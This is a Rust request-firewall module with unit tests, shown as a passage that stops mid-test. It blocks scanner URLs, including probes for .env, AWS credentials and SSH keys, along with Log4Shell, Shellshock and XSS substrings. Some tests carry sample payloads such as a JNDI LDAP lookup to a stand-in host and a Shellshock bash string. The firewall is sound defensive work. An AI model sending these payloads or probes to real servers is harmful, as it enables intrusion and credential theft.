//! Request firewall: decides, from the method, raw target and headers alone, whether a request is
//! refused before any handler sees it. Owns the block lists (scanner URLs, injection substrings,
//! proxy-only headers), the origin-form guard and the canonical-path check. Port of
//! `ovh.atlasinc.waf.WAFFilter` as the idp configures it (defaults + `CanonicalPaths.ENFORCE`).
//!
//! Servlet value -> value used here:
//! - `getRequestURI()` -> `uri.path()`: both are the undecoded path without the query.
//! - `getQueryString()` -> `uri.query()`.
//! - `getHeaderNames()`/`getHeaders(name)` -> `HeaderMap::keys()`/`get_all(name)`; values are
//!   matched as bytes, which equals Tomcat's ISO-8859-1 strings for the ASCII patterns.
//!
//! Where the servers differ before this code runs:
//! - Tomcat answers 400 itself for raw `\ { } | ^ [ ] " < >` and backtick, non-ASCII bytes and
//!   `#` in the target, and for `%2F` in the path. hyper also refuses `" < >`, backtick, space
//!   and control characters, but passes `\ { } | ^ [ ]` and bytes >= 0x80 and silently drops a
//!   `#fragment`. The checks below see more than the Java filter did, never less.
//! - HTTP/2: Tomcat exposes `:authority` as the `host` header, hyper keeps it in the URI, so the
//!   URI authority is scanned as if it were that header.
//! - Absolute-form `GET http://host/p`: Tomcat strips `http(s)://host` and the filter saw `/p`;
//!   `uri.path()` gives the same. Any other scheme reached the filter whole and was malformed.

use std::collections::{HashMap, HashSet};

use axum::http::header::CONTENT_TYPE;
use axum::http::{HeaderMap, HeaderName, Method, StatusCode, Uri};

/// URL patterns frequently hit by mass scanners. Forms: exact `/a`, subtree `/a/**` (not `/a`
/// itself), segment at any depth `**/.git/**`, segment suffix at any depth `*.php`; the last two
/// match case-insensitively.
pub const DEFAULT_BLOCKED_URLS: &[&str] = &[
    // WordPress family
    "/wp-admin",
    "/wp-admin/**",
    "/wp-content/**",
    "/wp-includes/**",
    "/wordpress/**",
    "/wp-json/**",
    // Joomla
    "/administrator/**",
    "/modules/mod_simplefileuploadv1.3/**",
    // Struts2 (Java)
    "/fileupload/**",
    "/s2/**",
    "/s2_066_war_exploded/**",
    "/upload.action",
    // Confluence RCE
    "/json/setup-restore.action",
    // JMX / Jolokia / Elasticsearch
    "/jolokia/**",
    "/_search",
    // Jenkins
    "/asynchPeople/**",
    "/credentials/**",
    "/whoAmI/**",
    // CGI / OpenCart / GeoServer / Consul / Drupal
    "/cgi-bin/**",
    "/admin/controller/extension/**",
    "/geoserver/**",
    "/v1/kv/**",
    "/api/users/admin/check",
    // Database admin UIs
    "/phpmyadmin/**",
    "/pma/**",
    // Servlet protected dirs (never externally served; an external request for them is a
    // path-traversal / misconfiguration probe for descriptors and compiled classes)
    "**/WEB-INF/**",
    "**/META-INF/**",
    // VCS metadata exposure
    "**/.git/**",
    "**/.svn/**",
    "**/.hg/**",
    // Config / secret files
    "**/.env",
    "**/.aws/**",
    "**/.ssh/**",
    "**/.htaccess",
    "**/.htpasswd",
    "/env-vars.html",
    // IDE leftovers
    "**/.idea/**",
    "**/.vscode/**",
    // AI agent / tooling config dir
    "**/.openclaw/**",
    // Adobe AEM / Scene7 viewers
    "**/s7viewers/**",
    "/libs/dam/**",
    "/scene7/**",
    "/sdscene7/**",
    "/is/image",
    "/is/image/**",
    // FCKeditor / CKeditor file-manager probes (case-insensitive segment match)
    "**/filemanager/**",
    "**/fckeditor/**",
    "**/ckeditor/**",
    // API doc discovery
    "/swagger",
    "/swagger/**",
    "/api-docs",
    "/api-docs/**",
    "/apidocs",
    "/apidocs/**",
    "/api/docs",
    "/api/docs/**",
    // OAuth / Spring endpoint probes (app never serves these)
    "/oauth/idp/logout",
    "/test",
    // Spring Boot's error page; a direct external request is a stack-trace/info disclosure probe.
    "/error",
    // PHP composer dir
    "/vendor",
    "/vendor/**",
    // PHP probes (case-insensitive)
    "*.php",
    // Backup / editor swap files
    "*.bak",
    "*.swp",
];

/// Substrings searched case-insensitively in the path, the query and every header name and value.
pub const DEFAULT_BLOCKED_SUBSTRINGS: &[&str] = &[
    // Log4Shell (CVE-2021-44228) and obfuscation envelopes
    "${jndi:",
    "${${",
    // Other Log4j lookups (info disclosure: env vars, system properties)
    "${env:",
    "${sys:",
    // Shellshock (CVE-2014-6271) bash function injection in headers
    "() {",
    // Reflected-XSS probe markers; matched lowercased so URL-encoded '<' (%3c/%3C) hits.
    "<script",
    "%3cscript",
    "<svg",
    "%3csvg",
    "ontoggle",
    "onerror",
];

/// Headers whose mere presence refuses the request: only a trusted proxy may set them, and the
/// idp sits behind none that does.
pub const DEFAULT_BLOCKED_HEADERS: &[&str] = &["X-Forwarded-Prefix"];

/// Pattern reported when the request target is not in origin-form.
pub const MALFORMED_TARGET: &str = "__malformed-request-target__";
/// Pattern reported for a path that routing would read differently from its raw form.
pub const NON_CANONICAL_PATH: &str = "__non-canonical-path__";

#[derive(Clone, Copy, PartialEq, Eq)]
enum CanonicalPaths {
    Off,
    Enforce,
}

pub struct Waf {
    urls: PathRules,
    substrings: Substrings,
    /// lower-case header name -> configured spelling, which is the reported pattern
    headers: HashMap<String, &'static str>,
    canonical: CanonicalPaths,
}

impl Waf {
    /// The idp configuration: every default list, non-canonical paths refused.
    pub fn enforcing() -> Self {
        Self {
            urls: PathRules::of(DEFAULT_BLOCKED_URLS).expect("default URL patterns are valid"),
            substrings: Substrings::of(DEFAULT_BLOCKED_SUBSTRINGS).expect("default substrings are valid"),
            headers: header_rules(DEFAULT_BLOCKED_HEADERS).expect("default header names are valid"),
            canonical: CanonicalPaths::Enforce,
        }
    }

    /// The pattern that refuses this request, or `None` to pass it on. Order: malformed target,
    /// URL block list, substrings in path then query, headers (blocked name, substring in the
    /// name, substring in each value), and last the canonical-path check.
    ///
    /// Java answers a refusal with [`Waf::refusal_response`], calls nothing further down the
    /// chain and logs nothing.
    pub fn refused_pattern(&self, method: &Method, uri: &Uri, headers: &HeaderMap) -> Option<String> {
        self.blocked_pattern(method, uri, headers)
            .or_else(|| self.non_canonical_pattern(uri.path()))
            .map(str::to_owned)
    }

    /// 8 lower-case hex digits of Java's `String.hashCode()` of the pattern; identifies the
    /// pattern in a response body without leaking it.
    pub fn code_for(pattern: &str) -> String {
        let hash = pattern
            .encode_utf16()
            .fold(0u32, |hash, unit| hash.wrapping_mul(31).wrapping_add(u32::from(unit)));
        format!("{hash:08x}")
    }

    /// Java's answer to a refused request: 400, `Content-Type: text/plain;charset=US-ASCII`, body
    /// `___:<code_for(pattern)>` (12 bytes, hyper derives the same `Content-Length: 12`).
    pub fn refusal_response(pattern: &str) -> (StatusCode, [(HeaderName, &'static str); 1], String) {
        let body = format!("___:{}", Self::code_for(pattern));
        (
            StatusCode::BAD_REQUEST,
            [(CONTENT_TYPE, "text/plain;charset=US-ASCII")],
            body,
        )
    }

    fn blocked_pattern(&self, method: &Method, uri: &Uri, headers: &HeaderMap) -> Option<&'static str> {
        let path = uri.path();
        if has_foreign_scheme(uri) || is_malformed_target(method.as_str(), path) {
            return Some(MALFORMED_TARGET);
        }
        self.urls
            .find(path)
            .or_else(|| self.substrings.find_in(path))
            .or_else(|| self.substrings.find_in(uri.query().unwrap_or_default()))
            .or_else(|| self.find_in_authority(uri))
            .or_else(|| headers.keys().find_map(|name| self.find_in_header(headers, name)))
    }

    fn find_in_authority(&self, uri: &Uri) -> Option<&'static str> {
        self.substrings.find_in(uri.authority()?.as_str())
    }

    fn find_in_header(&self, headers: &HeaderMap, name: &HeaderName) -> Option<&'static str> {
        // HeaderName is already lower-case
        let blocked_name = self.headers.get(name.as_str()).copied();
        blocked_name
            .or_else(|| self.substrings.find(name.as_str().as_bytes()))
            .or_else(|| {
                let mut values = headers.get_all(name).iter();
                values.find_map(|value| self.substrings.find(&value.as_bytes().to_ascii_lowercase()))
            })
    }

    // after the block lists, so a scanner probe is reported by the list that names it
    fn non_canonical_pattern(&self, path: &str) -> Option<&'static str> {
        if self.canonical == CanonicalPaths::Off {
            return None;
        }
        canonical_violation(path).map(|_| NON_CANONICAL_PATH)
    }
}

// Tomcat strips only http(s)://authority from an absolute-form target.
fn has_foreign_scheme(uri: &Uri) -> bool {
    uri.scheme_str()
        .is_some_and(|scheme| scheme != "http" && scheme != "https")
}

/// Whether the target is outside origin-form; the only other form accepted is `OPTIONS *`.
/// Authority-form (`CONNECT host:443`) has an empty path.
fn is_malformed_target(method: &str, request_uri: &str) -> bool {
    if request_uri.starts_with('/') {
        return false;
    }
    method != "OPTIONS" || request_uri != "*"
}

/// Why routing would read `raw_path` differently from its raw form, or `None`.
///
/// Raw-path checks see percent-encoding and `;params`, routing decodes and drops them, so
/// `/%73etup` and `/setup;x=1` would reach `/setup` yet skip a check on "/setup". Refusing encoded
/// letters, digits and `-._`, encoded separators, path parameters, dot and empty segments makes a
/// plain prefix match the raw path exactly when it matches the routed one. `%7E` stays allowed:
/// Java's URLEncoder emits it for `~` (Confluence personal space keys).
pub fn canonical_violation(raw_path: &str) -> Option<String> {
    if !raw_path.starts_with('/') {
        return None;
    }
    if raw_path.contains(';') {
        return Some("path parameters (;) are not accepted".into());
    }
    if raw_path.contains('\\') {
        return Some("a backslash is not accepted".into());
    }
    if raw_path.contains("//") {
        return Some("empty path segments (//) are not accepted".into());
    }
    let has_dot_segment = || raw_path.split('/').any(|segment| segment == "." || segment == "..");
    escape_violation(raw_path).or_else(|| has_dot_segment().then(|| "dot segments (. and ..) are not accepted".into()))
}

fn escape_violation(raw_path: &str) -> Option<String> {
    raw_path.match_indices('%').find_map(|(at, _)| {
        let escape: String = raw_path[at..].chars().take(3).collect();
        match decoded_escape(&escape) {
            None => Some(format!("{escape} is not a valid percent-escape")),
            Some('/' | '\\') => Some(format!("{escape} encodes a path separator")),
            Some(c) if c.is_ascii_alphanumeric() || "-._".contains(c) => {
                Some(format!("{escape} encodes '{c}' - send it unencoded"))
            }
            Some(_) => None,
        }
    })
}

fn decoded_escape(escape: &str) -> Option<char> {
    let mut digits = escape.chars().skip(1).map(|c| c.to_digit(16));
    let (high, low) = (digits.next()??, digits.next()??);
    char::from_u32(high * 16 + low)
}

fn header_rules(names: &[&'static str]) -> Result<HashMap<String, &'static str>, String> {
    let mut rules = HashMap::new();
    for &name in names {
        if name.is_empty() {
            return Err("Blocked header name is empty.".into());
        }
        rules.entry(name.to_ascii_lowercase()).or_insert(name);
    }
    Ok(rules)
}

/// Blocked URL patterns, each kept with the original pattern it reports. The first pattern added
/// wins when two claim the same key.
#[derive(Default)]
struct PathRules {
    exact: HashSet<&'static str>,
    /// path prefix (pattern without `/**`) -> pattern
    subtrees: HashMap<&'static str, &'static str>,
    /// lower-case segment -> pattern
    segments: HashMap<String, &'static str>,
    /// (lower-case suffix, pattern) in configured order
    suffixes: Vec<(String, &'static str)>,
}

impl PathRules {
    fn of(patterns: &[&'static str]) -> Result<Self, String> {
        let mut rules = Self::default();
        for &pattern in patterns {
            rules.add(pattern)?;
        }
        Ok(rules)
    }

    fn add(&mut self, pattern: &'static str) -> Result<(), String> {
        if pattern.is_empty() {
            return Err("Blocked URL pattern is empty.".into());
        }
        let any_depth = pattern.strip_prefix("**/");
        if let Some(suffix) = any_depth.unwrap_or(pattern).strip_prefix('*') {
            return self.add_suffix(pattern, suffix);
        }
        match any_depth {
            Some(segment) => self.add_segment(pattern, segment),
            None => self.add_anchored(pattern),
        }
    }

    fn add_suffix(&mut self, pattern: &'static str, suffix: &str) -> Result<(), String> {
        if suffix.is_empty() || suffix.contains(['/', '*']) {
            return Err(format!("'*<suffix>' must reference a single literal suffix: {pattern}"));
        }
        let suffix = suffix.to_lowercase();
        if self.suffixes.iter().all(|(known, _)| *known != suffix) {
            self.suffixes.push((suffix, pattern));
        }
        Ok(())
    }

    fn add_segment(&mut self, pattern: &'static str, body: &str) -> Result<(), String> {
        let segment = body.strip_suffix("/**").unwrap_or(body);
        if segment.is_empty() || segment.contains(['/', '*']) {
            return Err(format!(
                "'**/<segment>' must reference a single literal segment: {pattern}"
            ));
        }
        self.segments.entry(segment.to_lowercase()).or_insert(pattern);
        Ok(())
    }

    fn add_anchored(&mut self, pattern: &'static str) -> Result<(), String> {
        let subtree = pattern.strip_suffix("/**");
        let literal = subtree.unwrap_or(pattern);
        if !pattern.starts_with('/') {
            return Err(format!(
                "Blocked URL pattern must start with '/', '**/', or '*': {pattern}"
            ));
        }
        if literal.split('/').any(|segment| segment == "**") {
            return Err(format!("'**' is only allowed as the final segment: {pattern}"));
        }
        if literal.contains("**") {
            return Err(format!("'**' must be a whole segment: {pattern}"));
        }
        if literal.contains('*') {
            return Err(format!(
                "'*' is only allowed at the start of a suffix pattern: {pattern}"
            ));
        }
        match subtree {
            Some(prefix) => drop(self.subtrees.entry(prefix).or_insert(pattern)),
            None => drop(self.exact.insert(pattern)),
        }
        Ok(())
    }

    /// The pattern matching `path`: the shallowest subtree, else the exact path, else the first
    /// segment hit by a segment or suffix rule.
    fn find(&self, path: &str) -> Option<&'static str> {
        if !path.starts_with('/') {
            return None;
        }
        // scanners repeat '/' (//admin.php, /wp-admin//x) to slip past prefix filters
        let path = collapse_slashes(path);
        let mut prefixes = path.match_indices('/').map(|(at, _)| &path[..at]);
        prefixes
            .find_map(|prefix| self.subtrees.get(prefix).copied())
            .or_else(|| self.exact.get(path.as_str()).copied())
            .or_else(|| path.split('/').skip(1).find_map(|segment| self.find_segment(segment)))
    }

    fn find_segment(&self, segment: &str) -> Option<&'static str> {
        let segment = segment.to_lowercase();
        let by_name = self.segments.get(&segment).copied();
        by_name.or_else(|| {
            self.suffixes
                .iter()
                .find(|(suffix, _)| segment.ends_with(suffix))
                .map(|rule| rule.1)
        })
    }
}

fn collapse_slashes(path: &str) -> String {
    let mut collapsed = String::with_capacity(path.len());
    for c in path.chars() {
        if c == '/' && collapsed.ends_with('/') {
            continue;
        }
        collapsed.push(c);
    }
    collapsed
}

/// Case-insensitive substring rules as (lower-case needle, original pattern), in configured order.
struct Substrings(Vec<(String, &'static str)>);

impl Substrings {
    fn of(patterns: &[&'static str]) -> Result<Self, String> {
        if patterns.contains(&"") {
            return Err("Blocked substring is empty.".into());
        }
        Ok(Self(
            patterns
                .iter()
                .map(|&pattern| (pattern.to_lowercase(), pattern))
                .collect(),
        ))
    }

    fn find_in(&self, text: &str) -> Option<&'static str> {
        self.find(text.to_lowercase().as_bytes())
    }

    fn find(&self, lowered: &[u8]) -> Option<&'static str> {
        let contains = |needle: &[u8]| lowered.windows(needle.len()).any(|window| window == needle);
        self.0
            .iter()
            .find(|(needle, _)| contains(needle.as_bytes()))
            .map(|rule| rule.1)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Routing would send each of these to a handler other than what the raw path reads as.
    const NON_CANONICAL: &[&str] = &[
        "/%73etup/mek/reveal",
        "/login;x=1",
        "/ui/../setup",
        "/ui/./apps",
        "/ui/%2e%2e/setup",
        "//setup",
        "/ui//apps",
        "/ui%2Fapps",
        "/ui%5capps",
        "/ui\\apps",
        "/%6cogin",
        "/v2/%2Drepo",
        "/a/%5Fb",
        "/ui/apps/x/..",
        "/ui/apps/%zz",
        "/ui/apps/%4",
    ];

    /// What browsers, the CLIs, podman and Atlassian send - including encoded reserved characters and %7E.
    const CANONICAL: &[&str] = &[
        "/",
        "/ui",
        "/ui/apps/my-app_1.web",
        "/v2/team/app/blobs/sha256:4f2a",
        "/v2/team/app/manifests/sha256%3A4f2a",
        "/ownhq.css",
        "/wiki/spaces/%7Ekb/pages",
        "/share/A%20B%2C%20C",
        "/a/%C3%B3",
        "/.well-known/openid-configuration",
        "/forge/api/oauth/fetch/metadata",
    ];

    fn rules(patterns: &[&'static str]) -> PathRules {
        PathRules::of(patterns).expect("valid patterns")
    }

    fn default_substrings() -> Substrings {
        Substrings::of(DEFAULT_BLOCKED_SUBSTRINGS).expect("valid substrings")
    }

    fn assert_urls(rules: &PathRules, blocked: &[&str], passed: &[&str]) {
        for path in blocked {
            assert!(rules.find(path).is_some(), "{path} should be blocked");
        }
        for path in passed {
            assert_eq!(rules.find(path), None, "{path} should pass");
        }
    }

    fn assert_substrings(matcher: &Substrings, blocked: &[&str], passed: &[&str]) {
        for text in blocked {
            assert!(matcher.find_in(text).is_some(), "{text} should be blocked");
        }
        for text in passed {
            assert_eq!(matcher.find_in(text), None, "{text} should pass");
        }
    }

    fn rejection(patterns: &[&'static str]) -> String {
        PathRules::of(patterns)
            .err()
            .unwrap_or_else(|| panic!("{patterns:?} should be rejected"))
    }

    type Headers<'a> = &'a [(&'static str, &'a str)];

    fn refused(waf: &Waf, method: Method, target: &str, headers: Headers) -> Option<String> {
        let uri: Uri = target
            .parse()
            .unwrap_or_else(|e| panic!("hyper itself refuses {target}: {e}"));
        let mut map = HeaderMap::new();
        for (name, value) in headers {
            map.append(*name, value.parse().expect("header value"));
        }
        waf.refused_pattern(&method, &uri, &map)
    }

    fn refused_get(waf: &Waf, target: &str) -> Option<String> {
        refused(waf, Method::GET, target, &[])
    }

    #[test]
    fn should_match_only_the_exact_path_for_an_exact_pattern() {
        // given
        let trie = rules(&["/wp-admin"]);
        // when / then
        assert_urls(
            &trie,
            &["/wp-admin"],
            &["/wp-admin/", "/wp-admin/login.php", "/wp-admins", "/other"],
        );
    }

    #[test]
    fn should_match_descendants_but_not_the_bare_node_for_a_subtree_pattern() {
        // given
        let trie = rules(&["/wp-admin/**"]);
        // when / then
        assert_urls(
            &trie,
            &["/wp-admin/", "/wp-admin/login.php", "/wp-admin/a/b/c"],
            &["/wp-admin", "/wp-admins/login.php"],
        );
    }

    #[test]
    fn should_cover_node_and_descendants_when_exact_and_subtree_are_combined() {
        // given
        let trie = rules(&["/wp-admin", "/wp-admin/**"]);
        // when / then
        assert_urls(
            &trie,
            &["/wp-admin", "/wp-admin/", "/wp-admin/login.php"],
            &["/wp", "/other"],
        );
    }

    #[test]
    fn should_match_multiple_independent_patterns() {
        // given
        let trie = rules(&["/wp-admin/**", "/phpmyadmin/**", "/.env", "/xmlrpc.php"]);
        // when / then
        assert_urls(
            &trie,
            &["/wp-admin/login.php", "/phpmyadmin/index.php", "/.env", "/xmlrpc.php"],
            &["/wp-content/uploads/file.jpg", "/api/v1/health"],
        );
    }

    #[test]
    fn should_match_deep_paths_by_ancestor_subtree_rules() {
        // given
        let trie = rules(&["/a/**"]);
        // when / then
        assert_urls(&trie, &["/a/b/c/d/e/f/g"], &["/a", "/b/a/x"]);
    }

    #[test]
    fn should_pass_paths_outside_the_rules() {
        // given
        let trie = rules(&["/wp-admin/**"]);
        // when / then
        assert_urls(&trie, &[], &["/", "/api/v1/foo", "", "no-leading-slash"]);
    }

    #[test]
    fn should_match_root_anchored_patterns_case_sensitively() {
        // given: only the any-depth and suffix forms are case-insensitive
        let trie = rules(&["/wp-admin/**"]);
        // when / then
        assert_urls(&trie, &["/wp-admin/login.php"], &["/WP-ADMIN/login.php"]);
    }

    #[test]
    fn should_reject_a_pattern_without_leading_slash() {
        // given / when
        let message = rejection(&["wp-admin"]);
        // then
        assert!(message.contains("must start with '/'"), "{message}");
    }

    #[test]
    fn should_reject_a_wildcard_that_is_not_the_final_segment() {
        // given / when
        let message = rejection(&["/wp-admin/**/login"]);
        // then
        assert!(message.contains("only allowed as the final segment"), "{message}");
    }

    #[test]
    fn should_reject_a_wildcard_that_is_not_a_whole_segment() {
        // given / when / then
        rejection(&["/wp-admin**"]);
        rejection(&["/wp-**/foo"]);
    }

    #[test]
    fn should_reject_an_empty_pattern() {
        // given / when / then
        rejection(&[""]);
        assert!(header_rules(&[""]).is_err());
    }

    #[test]
    fn should_start_with_all_defaults() {
        // given / when
        let waf = Waf::enforcing();
        // then
        assert!(waf.urls.find("/wp-admin").is_some());
        assert!(waf.substrings.find_in("/${jndi:ldap://x/a}").is_some());
        assert!(waf.headers.contains_key("x-forwarded-prefix"));
    }

    #[test]
    fn should_layer_a_custom_substring_on_the_defaults() {
        // given
        let patterns = [DEFAULT_BLOCKED_SUBSTRINGS, &["x-attack-marker"]].concat();
        // when
        let matcher = Substrings::of(&patterns).expect("valid substrings");
        // then
        assert_substrings(&matcher, &["/p?q=x-attack-marker", "/${jndi:ldap://x/a}"], &[]);
    }

    #[test]
    fn should_layer_custom_urls_on_the_defaults() {
        // given
        let patterns = [DEFAULT_BLOCKED_URLS, &["/custom-secret/**"]].concat();
        // when
        let trie = rules(&patterns);
        // then
        assert_urls(&trie, &["/custom-secret/x", "/wp-admin"], &["/api"]);
    }

    #[test]
    fn should_layer_a_custom_header_on_the_defaults() {
        // given
        let names = [DEFAULT_BLOCKED_HEADERS, &["X-Custom-Bad"]].concat();
        // when
        let headers = header_rules(&names).expect("valid header names");
        // then
        assert!(headers.contains_key("x-custom-bad"));
        assert!(headers.contains_key("x-forwarded-prefix"));
    }

    #[test]
    fn should_report_the_configured_casing_of_a_blocked_header() {
        // given
        let waf = Waf::enforcing();
        // when
        let pattern = refused(&waf, Method::GET, "/ui", &[("x-forwarded-prefix", "/evil")]);
        // then
        assert_eq!(waf.headers.get("x-forwarded-prefix"), Some(&"X-Forwarded-Prefix"));
        assert_eq!(pattern.as_deref(), Some("X-Forwarded-Prefix"));
    }

    #[test]
    fn should_block_forwarded_prefix_by_default() {
        // given / when / then
        assert!(DEFAULT_BLOCKED_HEADERS.contains(&"X-Forwarded-Prefix"));
    }

    #[test]
    fn should_drop_a_default_url() {
        // given
        let patterns: Vec<_> = DEFAULT_BLOCKED_URLS
            .iter()
            .copied()
            .filter(|p| *p != "/error")
            .collect();
        // when
        let trie = rules(&patterns);
        // then
        assert_urls(&trie, &["/test"], &["/error"]);
    }

    #[test]
    fn should_drop_a_default_substring() {
        // given
        let patterns: Vec<_> = DEFAULT_BLOCKED_SUBSTRINGS
            .iter()
            .copied()
            .filter(|p| *p != "<script")
            .collect();
        // when
        let matcher = Substrings::of(&patterns).expect("valid substrings");
        // then
        assert_substrings(&matcher, &["/${jndi:ldap://x/a}"], &["<script>alert(1)</script>"]);
    }

    #[test]
    fn should_pass_a_header_that_is_no_longer_blocked() {
        // given
        let waf = Waf {
            headers: header_rules(&[]).expect("no names"),
            ..Waf::enforcing()
        };
        // when
        let passed = refused(&waf, Method::GET, "/ui", &[("x-forwarded-prefix", "/p")]);
        let probe = refused_get(&waf, "/wp-admin");
        // then
        assert_eq!(passed, None);
        assert_eq!(probe.as_deref(), Some("/wp-admin"));
    }

    #[test]
    fn should_keep_exact_and_subtree_apart_at_the_same_node() {
        // given
        let trie = rules(&["/a/b", "/a/b/**"]);
        // when / then
        assert_urls(&trie, &["/a/b", "/a/b/c"], &["/a", "/a/b2"]);
    }

    #[test]
    fn should_cover_observed_scanner_uris_with_the_default_blocklist() {
        // given
        let trie = rules(DEFAULT_BLOCKED_URLS);
        // when / then: sampled from production access logs of scanner traffic
        let blocked = [
            "/wp-admin/admin.php",
            "/wp-content/plugins/ait-csv-import-export/admin/upload-handler.php",
            "/fileupload/demoupload.jsp",
            "/fileupload/upload.action",
            "/fileupload/toolsAny",
            "/s2/upload.action",
            "/s2_066_war_exploded/upload.action",
            "/upload.action",
            "/json/setup-restore.action",
            "/jolokia/read/getDiagnosticOptions",
            "/_search",
            "/wp-admin/",
            "/wp-admin/js/",
            "/wp-admin/css/colors/midnight/about.php",
            "/wp-includes/blocks/post-comments-form/",
            "/wp-includes/Text/Diff/Engine/about.php",
            "/wp-content/themes/wp-pridmag/init.php",
            "/wp-content/plugins/TOPXOH/wDR.php",
            "/wordpress/wp-admin/maint/",
            "/administrator/",
            "/modules/mod_simplefileuploadv1.3/elements/filemanager.php",
            "/cgi-bin/",
            "/cgi-bin/admin.php",
            "/asynchPeople/",
            "/credentials/",
            "/credentials/store/system/domain/_/",
            "/whoAmI/",
            "/admin/controller/extension/",
            "/geoserver/web/",
            "/v1/kv/",
            "/api/users/admin/check",
            "/.git/config",
            "/static/.git/config",
            "/env-vars.html",
            "/admin.php",
            "/edit.php",
            "/themes.php",
            "/adminfuns.php",
            "/abcd.php",
            "/a1.php",
            "/f6.php",
            "/av.php",
            "/xwpg.php",
            "/dropdown.php",
            // hardening additions (not in the original logs but commonly probed)
            "/WEB-INF/web.xml",
            "/static/WEB-INF/classes/application.properties",
            "/web-inf/web.xml",
            "/META-INF/MANIFEST.MF",
            "/.env",
            "/api/.env",
            "/.aws/credentials",
            "/static/.aws/config",
            "/.ssh/id_rsa",
            "/foo/.ssh/authorized_keys",
            "/.htaccess",
            "/subdir/.htpasswd",
            "/.svn/entries",
            "/.hg/store",
            "/.idea/workspace.xml",
            "/.vscode/settings.json",
            "/phpmyadmin/index.php",
            "/pma/index.php",
            "/backup.bak",
            "/database.sql.bak",
            "/some/.file.swp",
            // Adobe AEM / Scene7, editor file-managers, API docs, vendor, .openclaw
            "/libs/dam/viewers/s7viewers/html5/genericSpinMobile.html",
            "/libs/dam/viewers/genericSpinMobile.html",
            "/content/dam/viewers/s7viewers/html5/mixedMedia.html",
            "/etc/dam/viewers/s7viewers/html5/mixedMedia.html",
            "/apps/dam/viewers/s7viewers/html5/genericSpinMobile.html",
            "/sdscene7/s7viewers/html5/mixedMedia.html",
            "/scene7/s7viewers/html5/genericSpinMobile.html",
            "/is/image/",
            "/is/image/ASI/poc",
            "/fckeditor/editor/filemanager/connectors/uploadtest.html",
            "/FCKeditor/editor/filemanager/browser/default/browser.html",
            "/fckeditor/_samples/html/sample01.html",
            "/ckeditor/editor/filemanager/browser/default/browser.html",
            "/editor/filemanager/browser/default/browser.html",
            "/sites/all/libraries/fckeditor/editor/filemanager/browser/default/browser.html",
            "/.openclaw/agents/main/agent/models.json",
            "/swagger/",
            "/api-docs/",
            "/api/docs/",
            "/apidocs/",
            "/vendor/",
            "/oauth/idp/logout",
            "/test",
            "/error",
        ];
        let passed = [
            // /error is an exact rule: subpaths are not matched
            "/error/sub",
            // legitimate endpoints observed in the same logs
            "/health",
            "/search",
            "/.well-known/acme-challenge/xyz",
            "/apps/1232529/gate-gpt-llm-governance-approvals-chatgpt-proxy/",
            "/vendors/1221950/main.js",
            // near misses of the hardening rules
            "/environments",
            "/.environment",
            "/file.backup",
            "/manager/html",
            "/server-status",
        ];
        assert_urls(&trie, &blocked, &passed);
    }

    #[test]
    fn should_match_an_any_depth_segment_at_any_level() {
        // given
        let trie = rules(&["**/.git/**"]);
        // when / then: segment boundaries hold, a leading // does not bypass
        assert_urls(
            &trie,
            &[
                "/.git",
                "/.git/config",
                "/.git/refs/heads/main",
                "/static/.git/config",
                "/a/b/c/.git/HEAD",
                "//static/.git/config",
            ],
            &["/.gitignore", "/foo.gitlab/bar", "/dotgit/x"],
        );
    }

    #[test]
    fn should_treat_an_any_depth_pattern_without_trailing_wildcard_the_same() {
        // given
        let trie = rules(&["**/.git"]);
        // when / then
        assert_urls(&trie, &["/.git", "/.git/config", "/static/.git/HEAD"], &[]);
    }

    #[test]
    fn should_match_an_any_depth_segment_case_insensitively() {
        // given
        let trie = rules(&["**/fckeditor/**"]);
        // when / then
        assert_urls(
            &trie,
            &[
                "/fckeditor/editor/x.html",
                "/FCKeditor/editor/x.html",
                "/sites/all/FckEditor/browser.html",
            ],
            &["/fckeditorx/y"],
        );
    }

    #[test]
    fn should_match_a_suffix_pattern_at_any_depth() {
        // given
        let trie = rules(&["*.php"]);
        // when / then
        assert_urls(
            &trie,
            &[
                "/admin.php",
                "/edit.php",
                "/some/deeply/nested/probe.php",
                "/wp-content/themes/x/init.php",
            ],
            &["/admin", "/php", "/file.phps", "/foo.php.bak"],
        );
    }

    #[test]
    fn should_match_a_suffix_pattern_case_insensitively() {
        // given
        let trie = rules(&["*.php"]);
        // when / then
        assert_urls(&trie, &["/admin.PHP", "/admin.Php", "/some/dir/x.pHp"], &[]);
    }

    #[test]
    fn should_treat_a_suffix_pattern_with_any_depth_prefix_the_same() {
        // given
        let paths = ["/x.php", "/a/b/c.php", "//a.php", "/A.PHP"];
        // when / then
        assert_urls(&rules(&["*.php"]), &paths, &[]);
        assert_urls(&rules(&["**/*.php"]), &paths, &[]);
    }

    #[test]
    fn should_return_the_original_pattern_that_fired() {
        // given
        let trie = rules(&["/wp-admin", "/wp-admin/**", "**/.git/**", "*.php"]);
        // when / then: subtree wins over suffix
        assert_eq!(trie.find("/wp-admin"), Some("/wp-admin"));
        assert_eq!(trie.find("/wp-admin/login.php"), Some("/wp-admin/**"));
        assert_eq!(trie.find("/static/.git/config"), Some("**/.git/**"));
        assert_eq!(trie.find("/foo.php"), Some("*.php"));
        assert_eq!(trie.find("/api/v1/health"), None);
    }

    #[test]
    fn should_return_the_original_substring_that_fired() {
        // given
        let matcher = Substrings::of(&["${jndi:", "() {"]).expect("valid substrings");
        // when / then
        assert_eq!(matcher.find_in("/${jndi:ldap://x/}"), Some("${jndi:"));
        assert_eq!(matcher.find_in("/${JNDI:LDAP://x/}"), Some("${jndi:"));
        assert_eq!(matcher.find_in("() { :;}; /bin/bash"), Some("() {"));
        assert_eq!(matcher.find_in("/api/v1/health"), None);
        assert_eq!(matcher.find_in(""), None);
    }

    #[test]
    fn should_compute_the_code_as_hex_of_the_java_hash_code() {
        // given: values of String.format("%08x", pattern.hashCode())
        let expected = [
            ("/wp-admin", "f946408a"),
            ("${jndi:", "484daa1a"),
            ("*.php", "026675b4"),
            (NON_CANONICAL_PATH, "9b9c109e"),
            (MALFORMED_TARGET, "3c11aa61"),
            ("X-Forwarded-Prefix", "6af21b70"),
        ];
        for (pattern, code) in expected {
            // when / then
            assert_eq!(Waf::code_for(pattern), code, "{pattern}");
        }
    }

    #[test]
    fn should_reject_invalid_suffix_patterns() {
        // given: empty suffix, wildcard in suffix, slash in suffix, '*' inside a root-anchored pattern
        for pattern in ["*", "*.p*", "*/foo", "/foo*"] {
            // when / then
            rejection(&[pattern]);
        }
    }

    #[test]
    fn should_reject_an_any_depth_pattern_that_is_not_one_literal_segment() {
        // given
        for pattern in ["**/foo/bar/**", "**/**", "**/"] {
